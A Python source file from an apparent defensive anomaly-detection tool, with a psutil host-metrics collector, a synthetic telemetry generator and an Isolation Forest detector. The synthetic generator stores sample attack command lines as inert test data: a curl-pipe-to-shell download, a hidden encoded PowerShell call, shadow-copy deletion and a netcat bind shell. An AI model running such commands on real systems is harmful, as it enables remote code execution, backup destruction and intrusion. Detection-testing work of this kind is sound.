"""Built-in plugins: host and synthetic collectors, Isolation Forest detector."""

from __future__ import annotations

import time
from collections.abc import Iterable, Sequence
from typing import Any, ClassVar

import numpy as np
from sklearn.ensemble import IsolationForest

from tems.autostart import DEFAULT_INTERVAL as AUTOSTART_INTERVAL
from tems.autostart import AutostartWatcher, custom_locations, default_locations
from tems.collector import (
    FEATURES,
    AutostartChange,
    BaseCollector,
    Endpoint,
    Listener,
    ProcessEvent,
    Sample,
)
from tems.detector import BaseDetector
from tems.launches import DEFAULT_INTERVAL, LaunchWatcher
from tems.plugins.registry import register_collector, register_detector
from tems.sanitize import clean

#: At most this many endpoints are kept per sample.
MAX_ENDPOINTS = 256
#: At most this many process launches and listeners are reported per sample.
MAX_PROCESS_EVENTS = 64
MAX_LISTENERS = 128


@register_collector("system")
class SystemCollector(BaseCollector):
    """Reads host metrics with psutil. Makes no network calls.

    Counters (bytes sent, disk writes) are reported as per-interval deltas, so
    the detector sees rates rather than ever-growing totals. Each sample also
    lists remote endpoints (with owning process), the busiest process, the
    processes started since the previous sample (name, parent, path, command
    line, user, ancestors, SHA-256), the listening TCP ports, and changes to
    autostart locations (Run keys, services, scheduled tasks, cron, systemd,
    LaunchAgents, SSH keys...), for behavior rules.

    Launches are found by a :class:`~tems.launches.LaunchWatcher` that polls
    the process table every ``launch_interval`` seconds on its own thread, so
    short-lived processes (a one-shot command between two samples) are seen.

    Args:
        track_processes: Find the busiest process each sample (one pass over
            the process table). Disable on very constrained devices.
        track_launches: Report process launches and listening ports.
        launch_interval: Seconds between process-table polls for launches;
            0 polls only once per sample (no thread).
        hash_executables: Add each launched executable's SHA-256.
        autostart_interval: Seconds between scans of the autostart locations;
            None disables persistence telemetry.
        watch_paths: Extra files or directories to watch like autostart locations.
    """

    def __init__(
        self,
        track_processes: bool = True,
        track_launches: bool = True,
        launch_interval: float = DEFAULT_INTERVAL,
        hash_executables: bool = True,
        autostart_interval: float | None = AUTOSTART_INTERVAL,
        watch_paths: Iterable[str] = (),
    ) -> None:
        """Take initial readings; processes already running are not launches."""
        import psutil  # imported lazily so tests don't need host access

        if launch_interval < 0:
            raise ValueError("launch_interval must be >= 0")
        self._psutil = psutil
        self.track_processes = track_processes
        self._last_net = psutil.net_io_counters()
        self._last_disk = psutil.disk_io_counters()
        self._procs: dict[int, Any] = {}
        self._names: dict[int, str | None] = {}
        self.track_launches = track_launches
        self.launches: LaunchWatcher | None = None
        if track_launches:
            self.launches = LaunchWatcher(psutil, launch_interval, hash_executables).start()
        self.autostarts: AutostartWatcher | None = None
        if autostart_interval is not None:
            locations = default_locations() + custom_locations(watch_paths)
            self.autostarts = AutostartWatcher(locations, autostart_interval)
        psutil.cpu_percent(interval=None)  # prime the CPU counter
        if track_processes:
            self._busiest_process()  # prime per-process CPU counters

    def collect(self) -> Sample:
        """Read current host metrics, endpoints and the busiest process."""
        ps = self._psutil
        net = ps.net_io_counters()
        disk = ps.disk_io_counters()
        try:
            connections = ps.net_connections(kind="inet")
        except (ps.AccessDenied, PermissionError):
            connections = []  # needs elevated rights on some platforms

        endpoints = tuple(
            Endpoint(c.raddr.ip, c.raddr.port, c.pid, self._process_name(c.pid))
            for c in connections
            if c.raddr
        )[:MAX_ENDPOINTS]
        disk_write = (disk.write_bytes - self._last_disk.write_bytes) if disk else 0
        features = {
            "cpu_percent": ps.cpu_percent(interval=None),
            "mem_percent": ps.virtual_memory().percent,
            "net_bytes_sent": float(net.bytes_sent - self._last_net.bytes_sent),
            "net_bytes_recv": float(net.bytes_recv - self._last_net.bytes_recv),
            "net_connections": float(len(connections)),
            "process_count": float(len(ps.pids())),
            "disk_write_bytes": float(disk_write),
        }
        self._last_net, self._last_disk = net, disk
        listeners: tuple[Listener, ...] = ()
        started: tuple[ProcessEvent, ...] = ()
        lost = 0
        if self.track_launches:
            listen = ps.CONN_LISTEN
            listeners = tuple(
                Listener(c.laddr.port, str(c.laddr.ip), c.pid, self._process_name(c.pid))
                for c in connections
                if c.status == listen and c.laddr
            )[:MAX_LISTENERS]
            if self.launches is not None:
                started = self.launches.drain(MAX_PROCESS_EVENTS)
                lost = self.launches.take_dropped()
        changes: tuple[AutostartChange, ...] = ()
        if self.autostarts is not None:
            changes = self.autostarts.poll()
        return Sample(
            timestamp=time.time(),
            features=features,
            endpoints=endpoints,
            top_process=self._busiest_process() if self.track_processes else None,
            processes_started=started,
            listeners=listeners,
            autostart_changes=changes,
            launches_lost=lost,
        )

    def close(self) -> None:
        """Stop the launch watcher thread."""
        if self.launches is not None:
            self.launches.stop()

    def _process_name(self, pid: int | None) -> str | None:
        if not pid:
            return None
        if pid not in self._names:
            try:
                # Process names are attacker-controlled: neutralise control/bidi characters.
                self._names[pid] = clean(self._psutil.Process(pid).name(), 128)
            except self._psutil.Error:
                self._names[pid] = None
        return self._names[pid]

    def _busiest_process(self) -> str | None:
        """Name of the process with the most CPU since the previous call."""
        ps = self._psutil
        seen: set[int] = set()
        best_name, best_cpu = None, 0.0
        for proc in ps.process_iter():
            pid = proc.pid
            if pid == 0:  # Windows "System Idle Process"
                continue
            seen.add(pid)
            tracked = self._procs.setdefault(pid, proc)
            try:
                cpu = tracked.cpu_percent(None)
                if cpu > best_cpu:
                    best_name, best_cpu = clean(tracked.name(), 128), cpu
            except ps.Error:
                continue
        # Forget processes that have exited, so PIDs can be reused safely.
        self._procs = {pid: p for pid, p in self._procs.items() if pid in seen}
        self._names = {pid: n for pid, n in self._names.items() if pid in seen}
        return best_name


#: Example blocklisted address used by the synthetic attacks (TEST-NET-2, RFC 5737).
DEMO_IOC_IP = "198.51.100.42"


#: Address shown for simulated listeners: any interface (data only, nothing binds).
_SIMULATED_ANY = "*"


@register_collector("synthetic")
class SyntheticCollector(BaseCollector):
    """Seeded generator of plausible telemetry, for tests, demos and experiments.

    Traffic levels follow the mission phase (see :attr:`PROFILES`): EMCON is
    nearly silent, garrison is busy. Set ``anomaly_rate`` above 0 to inject
    exfiltration-like bursts; a share ``ioc_rate`` of them go to
    :data:`DEMO_IOC_IP`, which is in the example blocklist.

    Set ``behavior_rate`` above 0 to exercise behavior detection: that share of
    samples carries a malicious process launch (see :attr:`ATTACK_LAUNCHES`),
    and an implant calls :attr:`BEACON_IP` every :attr:`BEACON_PERIOD` samples.
    """

    realtime: ClassVar[bool] = False

    #: Default profile: (mean, std) per feature.
    BASELINE: ClassVar[dict[str, tuple[float, float]]] = {
        "cpu_percent": (20.0, 5.0),
        "mem_percent": (45.0, 4.0),
        "net_bytes_sent": (50_000.0, 10_000.0),
        "net_bytes_recv": (120_000.0, 25_000.0),
        "net_connections": (12.0, 3.0),
        "process_count": (140.0, 5.0),
        "disk_write_bytes": (200_000.0, 50_000.0),
    }
    #: Per-phase overrides of :attr:`BASELINE`.
    PROFILES: ClassVar[dict[str, dict[str, tuple[float, float]]]] = {
        "garrison": {
            "net_bytes_sent": (150_000.0, 30_000.0),
            "net_bytes_recv": (400_000.0, 80_000.0),
            "net_connections": (30.0, 5.0),
        },
        "emcon": {
            "net_bytes_sent": (800.0, 200.0),
            "net_bytes_recv": (1_500.0, 400.0),
            "net_connections": (1.0, 0.5),
        },
    }
    BENIGN_ENDPOINTS: ClassVar[tuple[tuple[str, int, str], ...]] = (
        ("10.20.0.5", 443, "sync-agent"),
        ("10.20.0.9", 8443, "chat-client"),
        ("192.168.50.2", 53, "resolver"),
    )
    BENIGN_PROCESSES: ClassVar[tuple[str, ...]] = ("sync-agent", "chat-client", "map-viewer")
    ATTACK_PROCESS = "svc-update"
    ATTACK_IP = "203.0.113.7"
    #: Listening ports of the simulated host: (port, process).
    BENIGN_LISTENERS: ClassVar[tuple[tuple[int, str], ...]] = ((22, "sshd"), (443, "nginx"))
    #: Malicious launches for ``behavior_rate``:
    #: (name, parent, cmdline, listen port, exe, ancestors above the parent).
    ATTACK_LAUNCHES: ClassVar[
        tuple[tuple[str, str, str, int | None, str | None, tuple[str, ...]], ...]
    ] = (
        ("sh", "nginx", "sh -c curl -s http://203.0.113.7/x.sh | sh", None, "/bin/sh", ()),
        ("powershell.exe", "WINWORD.EXE", "powershell.exe -nop -w hidden -enc " + "SQBFAFgA" * 6,
         None, None, ()),
        ("vssadmin.exe", "cmd.exe", "vssadmin.exe delete shadows /all /quiet", None, None, ()),
        ("nc", "bash", "nc -lvp 4444 -e /bin/sh", 4444, "/usr/bin/nc", ()),
        # A renamed implant posing as a Windows service host.
        ("svchost.exe", "explorer.exe", "svchost.exe -k netsvcs", None,
         "C:\\Users\\Public\\svchost.exe", ()),
        # A web shell that goes through cmd.exe: only the ancestry shows the web server.
        ("powershell.exe", "cmd.exe", "powershell.exe -c Get-LocalUser", None, None,
         ("w3wp.exe", "svchost.exe")),
    )  # fmt: skip
    #: Persistence for ``behavior_rate``: every this many samples, an implant adds an autostart.
    PERSISTENCE_PERIOD = 45
    PERSISTENCE_CHANGE = AutostartChange(
        kind="added", category="cron", location="/etc/cron.d/svc-telemetry",
        detail="",
    )  # fmt: skip
    BEACON_IP = "198.51.100.23"
    BEACON_PROCESS = "svc-telemetry"
    #: The implant connects once every this many samples (seconds of sample time).
    BEACON_PERIOD = 30

    def __init__(
        self,
        seed: int = 0,
        anomaly_rate: float = 0.0,
        ioc_rate: float = 0.0,
        behavior_rate: float = 0.0,
    ) -> None:
        """Create a generator; the same seed always yields the same samples."""
        for name, value in (
            ("anomaly_rate", anomaly_rate), ("ioc_rate", ioc_rate),
            ("behavior_rate", behavior_rate),
        ):  # fmt: skip
            if not 0.0 <= value <= 1.0:
                raise ValueError(f"{name} must be between 0 and 1")
        self._rng = np.random.default_rng(seed)
        # Context (endpoints, process names) uses its own stream so feature
        # values for a given seed do not depend on it.
        self._ctx_rng = np.random.default_rng(seed + 1_000_003)
        self._behavior_rng = np.random.default_rng(seed + 2_000_003)
        self.anomaly_rate = anomaly_rate
        self.ioc_rate = ioc_rate
        self.behavior_rate = behavior_rate
        self._next_pid = 40_000
        self.profile = "default"
        self._t = 0.0

    def on_phase_change(self, phase: str) -> None:
        """Switch to the phase's traffic profile (default if it has none)."""
        self.profile = phase if phase in self.PROFILES else "default"

    def collect(self) -> Sample:
        """Draw one sample, injecting an attack with probability ``anomaly_rate``."""
        self._t += 1.0
        params = {**self.BASELINE, **self.PROFILES.get(self.profile, {})}
        features = {
            name: max(0.0, float(self._rng.normal(mu, sigma)))
            for name, (mu, sigma) in params.items()
        }
        n_benign = min(len(self.BENIGN_ENDPOINTS), round(features["net_connections"]))
        endpoints = [
            Endpoint(ip, port, None, proc) for ip, port, proc in self.BENIGN_ENDPOINTS[:n_benign]
        ]
        top_process = str(self._ctx_rng.choice(self.BENIGN_PROCESSES))

        if self.anomaly_rate and self._rng.random() < self.anomaly_rate:
            features = self.inject_exfiltration(features)
            ioc = self.ioc_rate and self._ctx_rng.random() < self.ioc_rate
            target = DEMO_IOC_IP if ioc else self.ATTACK_IP
            endpoints.append(Endpoint(target, 443, None, self.ATTACK_PROCESS))
            top_process = self.ATTACK_PROCESS

        listeners = [
            Listener(port, _SIMULATED_ANY, None, proc) for port, proc in self.BENIGN_LISTENERS
        ]
        started: list[ProcessEvent] = []
        changes: tuple[AutostartChange, ...] = ()
        if self.behavior_rate:
            if int(self._t) % self.BEACON_PERIOD == 0:
                endpoints.append(Endpoint(self.BEACON_IP, 443, None, self.BEACON_PROCESS))
            if int(self._t) % self.PERSISTENCE_PERIOD == 0:
                changes = (self.PERSISTENCE_CHANGE,)
            if self._behavior_rng.random() < self.behavior_rate:
                index = int(self._behavior_rng.integers(len(self.ATTACK_LAUNCHES)))
                name, parent, cmdline, port, exe, ancestors = self.ATTACK_LAUNCHES[index]
                self._next_pid += 1
                started.append(
                    ProcessEvent(
                        pid=self._next_pid, name=name, ppid=self._next_pid - 1000,
                        parent_name=parent, exe=exe, cmdline=cmdline, create_time=self._t,
                        ancestors=ancestors,
                    )
                )  # fmt: skip
                if port is not None:
                    listeners.append(Listener(port, _SIMULATED_ANY, self._next_pid, name))
        return Sample(
            timestamp=self._t,
            features=features,
            endpoints=tuple(endpoints),
            top_process=top_process,
            processes_started=tuple(started),
            listeners=tuple(listeners),
            autostart_changes=changes,
        )

    @staticmethod
    def inject_exfiltration(features: dict[str, float]) -> dict[str, float]:
        """Return a copy of ``features`` that looks like a data exfiltration burst."""
        out = dict(features)
        out["net_bytes_sent"] *= 20
        out["net_connections"] += 40
        out["cpu_percent"] = min(100.0, out["cpu_percent"] + 30)
        return out


@register_detector("isolation_forest")
class IsolationForestDetector(BaseDetector):
    """Isolation Forest: unsupervised, cheap to train and score, SHAP-explainable.

    Scores follow the original Isolation Forest paper: values near 1 are
    anomalous and values well below 0.5 are normal.
    """

    def __init__(
        self,
        feature_names: Sequence[str] = FEATURES,
        n_estimators: int = 100,
        contamination: float | str = "auto",
        random_state: int = 42,
    ) -> None:
        """Create an unfitted Isolation Forest detector."""
        super().__init__(feature_names)
        self.model = IsolationForest(
            n_estimators=n_estimators,
            contamination=contamination,
            random_state=random_state,
        )

    def fit_matrix(self, X: np.ndarray) -> None:
        """Fit the forest on the baseline matrix."""
        self.model.fit(X)

    def score_matrix(self, X: np.ndarray) -> np.ndarray:
        """Return the paper's anomaly score in (0, 1] for each row."""
        # scikit-learn's score_samples returns the negated paper score.
        return np.asarray(-self.model.score_samples(X), dtype=float)

    @property
    def shap_model(self) -> Any:
        """The fitted forest, which SHAP's TreeExplainer supports."""
        return self.model
